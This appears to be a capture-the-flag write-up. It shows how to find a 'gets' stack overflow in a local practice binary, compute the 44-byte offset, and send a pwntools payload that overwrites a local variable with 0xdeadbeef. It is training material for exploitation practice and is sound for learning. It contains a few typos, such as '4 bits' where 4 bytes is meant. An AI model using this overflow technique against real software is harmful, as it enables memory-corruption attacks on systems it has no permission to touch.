1. find the vulnerable command and its  functions  `assume its gets`
   
   - disasimble FUNCTION
   calculate the offset 
find `lea    rax,[rbp-0x30]` before the `gets` = 48
as we want to rewrite the int we must find it  `mov    DWORD PTR [rbp-0x4],0x1234567` and its 4 bits 
we will delete it from our offset `0x30 - 0x4 = 44`
and exploit and make the payload as we know from do_input we want to rewrite `0xdeadbeef`

```python  
from pwn import *

io = process('./freek')
payload = b"A" * 44 + p32(0xdeadbeef)

# بدلاً من سطرين، نستخدم سطر واحد فقط:
io.sendlineafter(b"yes? ", payload)
#OR with
#print(io.recvuntil(b"yes? ").decode())
#io.sendline(payload)

print(io.recvall().decode())
```